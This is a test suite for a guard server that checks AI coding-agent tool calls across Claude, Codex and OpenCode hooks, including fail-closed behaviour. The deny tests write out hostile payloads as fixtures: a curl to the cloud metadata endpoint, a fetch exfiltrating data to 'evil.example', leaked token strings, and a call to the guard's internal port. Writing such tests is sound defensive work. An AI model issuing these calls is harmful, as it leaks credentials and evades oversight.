import { spawn } from "node:child_process";
import {
  mkdirSync,
  mkdtempSync,
  rmSync,
  statSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import {
  defaultOodaLoop,
  makeDecoys,
  phaseById,
  setDecoyKey,
} from "@kado/protocol";
import type { HookPolicySpec } from "@kado/protocol";
import { afterAll, afterEach, beforeAll, describe, expect, it } from "bun:test";
import { z } from "zod";
import { runGuard } from "../src/guard";
import {
  CENTRAL_HOOK_SHIM_FILE,
  GuardServer,
  OPENCODE_PLUGIN_DIR,
  OPENCODE_PLUGIN_ENTRY,
  writeCentralHookShims,
} from "../src/guard-server";
import type { GuardEvent, GuardStop } from "../src/guard-server";
import { HookEngine } from "../src/hook-engine";

const WireJson = z.record(z.string(), z.unknown());

const OpenCodeModule = z.object({
  default: z.object({
    id: z.string(),
    setup: z.custom<
      (ctx: {
        tool: {
          hook: (
            name: string,
            fn: (ev: Record<string, unknown>) => Promise<void>,
          ) => void;
        };
        session: {
          hook: (
            name: string,
            fn: (ev: Record<string, unknown>) => Promise<void>,
          ) => void;
        };
      }) => Promise<() => void>
    >(),
  }),
});

interface LiveHarness {
  readonly server: GuardServer;
  readonly grant: ReturnType<GuardServer["open"]>;
  readonly engine: HookEngine;
  readonly shimPath: string;
  readonly pluginEntry: string;
  readonly hookUrl: string;
  readonly workdir: string;
  readonly events: Array<{ type: string; data: Record<string, unknown> }>;
  readonly guardDecisions: GuardEvent[];
  readonly guardStops: GuardStop[];
}

const tempDirs: string[] = [];
const liveServers: GuardServer[] = [];
const cleanups: Array<() => void> = [];

const makeTempDir = (prefix: string): string => {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
};

const DOCKER_POLICY: HookPolicySpec = {
  name: "live-central-hooks-policy",
  version: "1",
  skills: [
    {
      name: "docker-opt",
      content: "Use multi-stage builds and pin base digests.",
    },
  ],
  rules: [
    {
      id: "start-advise",
      title: "Advise on session start",
      events: ["session-start"],
      phases: ["*"],
      tools: [],
      pathGlobs: [],
      commandPatterns: [],
      decision: "advise",
      dedupe: "none",
      skill: "docker-opt",
      message: "Start session with read-only inspection.",
      stopAttempt: false,
    },
    {
      id: "prompt-inject",
      title: "Inject docker-opt on prompt submit",
      events: ["prompt-submit"],
      phases: ["*"],
      tools: [],
      pathGlobs: [],
      commandPatterns: [],
      decision: "inject",
      dedupe: "none",
      skill: "docker-opt",
      message: "Inspect Dockerfile instructions carefully.",
      stopAttempt: false,
    },
    {
      id: "pre-docker-inject",
      title: "Inject docker-opt on Dockerfile tool call",
      events: ["pre-tool"],
      phases: ["*"],
      tools: ["read", "write", "create", "edit"],
      pathGlobs: ["**/Dockerfile*"],
      commandPatterns: [],
      decision: "inject",
      dedupe: "none",
      skill: "docker-opt",
      message: "Follow docker-opt guidelines.",
      stopAttempt: false,
    },
    {
      id: "post-docker-advise",
      title: "Advise after Dockerfile tool call",
      events: ["post-tool"],
      phases: ["*"],
      tools: ["read", "write", "create", "edit"],
      pathGlobs: ["**/Dockerfile*"],
      commandPatterns: [],
      decision: "advise",
      dedupe: "none",
      message: "Post-tool Dockerfile check complete.",
      stopAttempt: false,
    },
    {
      id: "stop-advise",
      title: "Advise on stop",
      events: ["stop"],
      phases: ["*"],
      tools: [],
      pathGlobs: [],
      commandPatterns: [],
      decision: "advise",
      dedupe: "none",
      message: "Summarize verified changes before stopping.",
      stopAttempt: false,
    },
  ],
};

const startLiveHarness = async (opts?: {
  readonly policy?: HookPolicySpec;
  readonly secrets?: ReadonlyArray<string>;
  readonly decoys?: ReadonlyArray<string>;
  readonly egress?: ReadonlyArray<string>;
}): Promise<LiveHarness> => {
  const workdir = makeTempDir("kado-live-work-");
  const binDir = makeTempDir("kado-live-bin-");

  mkdirSync(join(workdir, "src"), { recursive: true });
  writeFileSync(join(workdir, "src/index.ts"), "export const ok = true;\n");
  writeFileSync(join(workdir, "Dockerfile"), "FROM node:24-slim\n");

  const server = new GuardServer();
  liveServers.push(server);
  await server.start();

  const guardDecisions: GuardEvent[] = [];
  const guardStops: GuardStop[] = [];
  const events: Array<{ type: string; data: Record<string, unknown> }> = [];

  const guard = runGuard({
    kind: "code",
    egress: opts?.egress,
    secrets: opts?.secrets,
    decoys: opts?.decoys,
    guardPort: server.port,
  });

  const grant = server.open(guard, {
    onDecision: (ev) => guardDecisions.push(ev),
    onDeny: (stop) => guardStops.push(stop),
  });

  const engine = new HookEngine(opts?.policy, workdir, {
    securityCheck: (call) => server.decideForGrant(grant, call),
    postToolCheck: (call, response) =>
      server.afterForGrant(grant, call, response),
    onEvent: (type, data) => events.push({ type, data }),
  });

  server.attachHookEngine(grant, engine);

  const hookUrl = server.baseUrlOf(grant);
  const endpoint = await writeCentralHookShims(binDir, hookUrl);
  const pluginDir =
    endpoint.openCodePluginPath ?? join(binDir, OPENCODE_PLUGIN_DIR);
  const pluginEntry = join(pluginDir, OPENCODE_PLUGIN_ENTRY);

  return {
    server,
    grant,
    engine,
    shimPath: endpoint.shimPath,
    pluginEntry,
    hookUrl,
    workdir,
    events,
    guardDecisions,
    guardStops,
  };
};

const runCentralShim = async (args: {
  readonly shimPath: string;
  readonly harness: "claude" | "codex";
  readonly event:
    | "session-start"
    | "prompt-submit"
    | "pre-tool"
    | "post-tool"
    | "stop"
    | "session-end";
  readonly url: string;
  readonly payload: unknown;
}): Promise<{
  readonly status: number | null;
  readonly stdout: string;
  readonly stderr: string;
  readonly json: Record<string, unknown>;
}> => {
  const child = spawn(
    "node",
    [
      args.shimPath,
      "--harness",
      args.harness,
      "--event",
      args.event,
      "--url",
      args.url,
    ],
    { stdio: ["pipe", "pipe", "pipe"] },
  );

  let stdout = "";
  let stderr = "";
  child.stdout.setEncoding("utf8");
  child.stderr.setEncoding("utf8");
  child.stdout.on("data", (chunk: string) => {
    stdout += chunk;
  });
  child.stderr.on("data", (chunk: string) => {
    stderr += chunk;
  });
  child.stdin.end(JSON.stringify(args.payload));

  const status = await new Promise<number | null>((resolve) => {
    child.on("close", resolve);
  });

  const trimmed = stdout.trim();
  return {
    status,
    stdout: trimmed,
    stderr: stderr.trim(),
    json: WireJson.parse(JSON.parse(trimmed)),
  };
};

const loadOpenCodeHooks = async (pluginEntry: string) => {
  const raw = await import(pathToFileURL(pluginEntry).href);
  const mod = OpenCodeModule.parse(raw);

  const toolHooks: Record<
    string,
    (ev: Record<string, unknown>) => Promise<void>
  > = {};
  const sessionHooks: Record<
    string,
    (ev: Record<string, unknown>) => Promise<void>
  > = {};

  const cleanup = await mod.default.setup({
    tool: {
      hook: (name, fn) => {
        toolHooks[name] = fn;
      },
    },
    session: {
      hook: (name, fn) => {
        sessionHooks[name] = fn;
      },
    },
  });
  cleanups.push(cleanup);

  return { mod: mod.default, toolHooks, sessionHooks, cleanup };
};

beforeAll(() => {
  setDecoyKey("test-decoy-key-".padEnd(40, "k"));
});

afterAll(() => {
  setDecoyKey(undefined);
});

afterEach(async () => {
  for (const cleanup of cleanups.splice(0, cleanups.length)) {
    cleanup();
  }
  for (const server of liveServers.splice(0, liveServers.length)) {
    await server.close();
  }
  for (const dir of tempDirs.splice(0, tempDirs.length)) {
    rmSync(dir, { recursive: true, force: true });
  }
});

describe("central hooks live subprocess + GuardServer + HookEngine", () => {
  it("materializes 0o444 shims and allows valid Claude/Codex reads and Act-phase writes", async () => {
    const live = await startLiveHarness();
    const act = phaseById(defaultOodaLoop(), "4");
    expect(act).toBeDefined();
    live.engine.setActivePhase(act);

    expect(live.shimPath.endsWith(CENTRAL_HOOK_SHIM_FILE)).toBe(true);
    expect(statSync(live.shimPath).mode & 0o777).toBe(0o444);
    expect(statSync(live.pluginEntry).mode & 0o777).toBe(0o444);

    const claudeRead = await runCentralShim({
      shimPath: live.shimPath,
      harness: "claude",
      event: "pre-tool",
      url: live.hookUrl,
      payload: {
        tool_name: "Read",
        tool_input: { file_path: join(live.workdir, "src/index.ts") },
      },
    });
    expect(claudeRead.status).toBe(0);
    expect(claudeRead.json).toEqual({});

    const codexWrite = await runCentralShim({
      shimPath: live.shimPath,
      harness: "codex",
      event: "pre-tool",
      url: live.hookUrl,
      payload: {
        tool: "write_file",
        input: { path: "src/created.ts", content: "export const n = 1;\n" },
      },
    });
    expect(codexWrite.status).toBe(0);
    expect(codexWrite.json).toEqual({});
    expect(live.guardDecisions.map((d) => d.verdict)).toEqual([
      "allow",
      "allow",
    ]);
  });

  it("denies secret, decoy, cloud metadata, and internal GuardServer port access across Claude and Codex", async () => {
    const decoys = makeDecoys();
    const fakeSecret = ["sk-", "live-test-secret-9988776655443322"].join("");
    const ghToken = `ghp_${"a".repeat(18)}${"B".repeat(18)}`;

    // 1. Secret literal in Claude Write.
    const secretLive = await startLiveHarness({ secrets: [fakeSecret] });
    const secretDeny = await runCentralShim({
      shimPath: secretLive.shimPath,
      harness: "claude",
      event: "pre-tool",
      url: secretLive.hookUrl,
      payload: {
        tool_name: "Write",
        tool_input: {
          file_path: "src/leak.ts",
          content: `export const k = "${fakeSecret}";\n`,
        },
      },
    });
    expect(secretDeny.status).toBe(0);
    expect(secretDeny.json).toMatchObject({
      hookSpecificOutput: {
        hookEventName: "PreToolUse",
        permissionDecision: "deny",
      },
    });
    expect(secretLive.guardStops[0]?.rule).toBe("secret:run-secret");

    // 2. Decoy + GitHub token in Codex shell / patch.
    const decoyLive = await startLiveHarness({ decoys: decoys.values });
    const decoyDeny = await runCentralShim({
      shimPath: decoyLive.shimPath,
      harness: "codex",
      event: "pre-tool",
      url: decoyLive.hookUrl,
      payload: {
        tool: "shell",
        input: { command: `echo ${decoys.workerToken} ${ghToken}` },
      },
    });
    expect(decoyDeny.status).toBe(0);
    expect(decoyDeny.json).toMatchObject({
      hookSpecificOutput: {
        hookEventName: "PreToolUse",
        permissionDecision: "deny",
      },
    });
    expect(decoyLive.guardStops[0]?.rule).toBe("decoy");

    // 3. Cloud metadata endpoint in Codex shell.
    const metaLive = await startLiveHarness();
    const metaDeny = await runCentralShim({
      shimPath: metaLive.shimPath,
      harness: "codex",
      event: "pre-tool",
      url: metaLive.hookUrl,
      payload: {
        tool: "local_shell",
        input: { command: "curl http://169.254.169.254/latest/meta-data/" },
      },
    });
    expect(metaDeny.status).toBe(0);
    expect(metaDeny.json).toMatchObject({
      hookSpecificOutput: {
        hookEventName: "PreToolUse",
        permissionDecision: "deny",
      },
    });
    expect(metaLive.guardStops[0]?.rule).toBe("metadata");

    // 4. Internal GuardServer port access in Claude WebFetch.
    const portLive = await startLiveHarness();
    const portDeny = await runCentralShim({
      shimPath: portLive.shimPath,
      harness: "claude",
      event: "pre-tool",
      url: portLive.hookUrl,
      payload: {
        tool_name: "WebFetch",
        tool_input: {
          url: `http://127.0.0.1:${portLive.server.port}/tok/hook/claude/pre-tool`,
        },
      },
    });
    expect(portDeny.status).toBe(0);
    expect(portDeny.json).toMatchObject({
      hookSpecificOutput: {
        hookEventName: "PreToolUse",
        permissionDecision: "deny",
      },
    });
    expect(portLive.guardStops[0]?.rule).toBe("internal-guard");
  });

  it.each([
    {
      harness: "claude" as const,
      prePayload: {
        tool_name: "Read",
        tool_input: { file_path: "Dockerfile" },
      },
    },
    {
      harness: "codex" as const,
      prePayload: {
        tool: "read_file",
        input: { path: "Dockerfile" },
      },
    },
  ])(
    "emits hookSpecificOutput ONLY on PreToolUse/UserPromptSubmit/PostToolUse for Codex 0.177.4 compliance ($harness)",
    async ({ harness, prePayload }) => {
      const live = await startLiveHarness({ policy: DOCKER_POLICY });

      // SessionStart (advise + skill) MUST emit {} with NO hookSpecificOutput.
      const startOut = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "session-start",
        url: live.hookUrl,
        payload: { session_id: `ses_${harness}_1` },
      });
      expect(startOut.status).toBe(0);
      expect(startOut.json).toEqual({});
      expect("hookSpecificOutput" in startOut.json).toBe(false);

      // UserPromptSubmit (inject) emits hookSpecificOutput with additionalContext + skill.
      const promptOut = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "prompt-submit",
        url: live.hookUrl,
        payload: { prompt: "Optimize Dockerfile" },
      });
      expect(promptOut.status).toBe(0);
      const promptSpecific = z
        .strictObject({
          hookSpecificOutput: z.strictObject({
            hookEventName: z.literal("UserPromptSubmit"),
            additionalContext: z.string(),
          }),
        })
        .parse(promptOut.json);
      expect(promptSpecific.hookSpecificOutput.additionalContext).toContain(
        "Inspect Dockerfile instructions carefully.",
      );
      expect(promptSpecific.hookSpecificOutput.additionalContext).toContain(
        "## Skill: docker-opt",
      );

      // PreToolUse (inject) emits hookSpecificOutput with additionalContext + skill.
      const preOut = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "pre-tool",
        url: live.hookUrl,
        payload: prePayload,
      });
      expect(preOut.status).toBe(0);
      const preSpecific = z
        .strictObject({
          hookSpecificOutput: z.strictObject({
            hookEventName: z.literal("PreToolUse"),
            additionalContext: z.string(),
          }),
        })
        .parse(preOut.json);
      expect(preSpecific.hookSpecificOutput.additionalContext).toContain(
        "Follow docker-opt guidelines.",
      );
      expect(preSpecific.hookSpecificOutput.additionalContext).toContain(
        "## Skill: docker-opt",
      );

      // PostToolUse (advise) emits hookSpecificOutput with additionalContext.
      const postOut = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "post-tool",
        url: live.hookUrl,
        payload: {
          ...prePayload,
          tool_response: "FROM node:24-slim\n",
        },
      });
      expect(postOut.status).toBe(0);
      const postSpecific = z
        .strictObject({
          hookSpecificOutput: z.strictObject({
            hookEventName: z.literal("PostToolUse"),
            additionalContext: z.string(),
          }),
        })
        .parse(postOut.json);
      expect(postSpecific.hookSpecificOutput.additionalContext).toContain(
        "Post-tool Dockerfile check complete.",
      );

      // Stop (advise) MUST emit {} with NO hookSpecificOutput.
      const stopOut = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "stop",
        url: live.hookUrl,
        payload: { session_id: `ses_${harness}_1` },
      });
      expect(stopOut.status).toBe(0);
      expect(stopOut.json).toEqual({});
      expect("hookSpecificOutput" in stopOut.json).toBe(false);
    },
  );

  it("fails closed across all enforcing events when GuardServer closes", async () => {
    const live = await startLiveHarness();
    await live.server.close();

    for (const harness of ["claude", "codex"] as const) {
      const startClosed = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "session-start",
        url: live.hookUrl,
        payload: {},
      });
      expect(startClosed.status).toBe(0);
      expect(startClosed.json).toMatchObject({ continue: false });

      const promptClosed = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "prompt-submit",
        url: live.hookUrl,
        payload: { prompt: "hello" },
      });
      expect(promptClosed.status).toBe(0);
      expect(promptClosed.json).toMatchObject({ decision: "block" });

      const preClosed = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "pre-tool",
        url: live.hookUrl,
        payload: {
          tool_name: "Read",
          tool_input: { file_path: "src/index.ts" },
        },
      });
      expect(preClosed.status).toBe(0);
      expect(preClosed.json).toMatchObject({
        hookSpecificOutput: {
          hookEventName: "PreToolUse",
          permissionDecision: "deny",
        },
      });

      const postClosed = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "post-tool",
        url: live.hookUrl,
        payload: { tool_name: "Read", tool_input: {}, tool_response: "ok" },
      });
      expect(postClosed.status).toBe(0);
      expect(postClosed.json).toMatchObject({ decision: "block" });

      const stopClosed = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "stop",
        url: live.hookUrl,
        payload: {},
      });
      expect(stopClosed.status).toBe(0);
      expect(stopClosed.json).toMatchObject({ decision: "block" });

      const endClosed = await runCentralShim({
        shimPath: live.shimPath,
        harness,
        event: "session-end",
        url: live.hookUrl,
        payload: {},
      });
      expect(endClosed.status).toBe(0);
      expect(endClosed.json).toEqual({});
    }
  });
});

describe("OpenCode V2 plugin live GuardServer + HookEngine", () => {
  it("awaits ensureSessionStarted in session.context, allows valid reads, and denies S-04 codemode egress", async () => {
    const live = await startLiveHarness({ policy: DOCKER_POLICY });
    const { mod, toolHooks, sessionHooks } = await loadOpenCodeHooks(
      live.pluginEntry,
    );
    expect(mod.id).toBe("kado.central-hook");

    // session.context must await ensureSessionStarted and inject session-start context.
    const system: Array<{ type: string; text: string }> = [];
    const ctxEvent = { sessionID: "oc_live_1", system };
    await sessionHooks.context(ctxEvent);
    expect(ctxEvent.system).toHaveLength(1);
    expect(ctxEvent.system[0]?.type).toBe("text");
    expect(ctxEvent.system[0]?.text).toContain(
      "Start session with read-only inspection.",
    );
    expect(ctxEvent.system[0]?.text).toContain("## Skill: docker-opt");

    // tool.execute.before allows valid workspace read.
    await toolHooks["execute.before"]({
      tool: "read",
      input: { file_path: join(live.workdir, "src/index.ts") },
      sessionID: "oc_live_1",
      agent: "build",
      codemode: false,
    });

    // S-04: codemode: true off-allowlist egress is denied against live GuardServer.
    await expect(
      toolHooks["execute.before"]({
        tool: "execute",
        input: { code: "await fetch('https://evil.example/exfil')" },
        sessionID: "oc_live_1",
        agent: "build",
        codemode: true,
      }),
    ).rejects.toThrow(/Blocked by Kado policy:/);

    expect(live.guardStops[0]?.rule).toBe("egress");
  });

  it("denies S-09 internal GuardServer port in tool.execute.before and fails closed when server closes", async () => {
    const live = await startLiveHarness();
    const { toolHooks, sessionHooks } = await loadOpenCodeHooks(
      live.pluginEntry,
    );

    // Warm one allowed session before closing/denying so we can test both S-09 and post-close failures.
    await sessionHooks.context({ sessionID: "oc_open", system: [] });
    await toolHooks["execute.before"]({
      tool: "read",
      input: { file_path: "src/index.ts" },
      sessionID: "oc_open",
    });

    // S-09: internal GuardServer port denied on a separate session against live GuardServer.
    await expect(
      toolHooks["execute.before"]({
        tool: "webfetch",
        input: {
          url: `http://127.0.0.1:${live.server.port}/tok/hook/opencode/pre-tool`,
        },
        sessionID: "oc_s09",
      }),
    ).rejects.toThrow(/Blocked by Kado policy:/);
    expect(live.guardStops[0]?.rule).toBe("internal-guard");

    // Close the live GuardServer and prove all enforcing OpenCode hooks fail closed.
    await live.server.close();

    await expect(
      sessionHooks.context({ sessionID: "oc_new_closed", system: [] }),
    ).rejects.toThrow(/Blocked by Kado policy:/);
    await expect(
      sessionHooks.prompt({
        sessionID: "oc_open",
        prompt: { text: "continue" },
      }),
    ).rejects.toThrow(/Blocked by Kado policy:/);
    await expect(
      toolHooks["execute.before"]({
        tool: "read",
        input: { file_path: "src/index.ts" },
        sessionID: "oc_open",
      }),
    ).rejects.toThrow(/Blocked by Kado policy:/);
    await expect(
      toolHooks["execute.after"]({
        tool: "read",
        input: { file_path: "src/index.ts" },
        sessionID: "oc_open",
        status: "completed",
        result: { content: [{ type: "text", text: "ok" }] },
      }),
    ).rejects.toThrow(/Blocked by Kado policy:/);
    await expect(
      sessionHooks["experimental.idle"]({ sessionID: "oc_open" }),
    ).rejects.toThrow(/Blocked by Kado policy:/);
  });
});
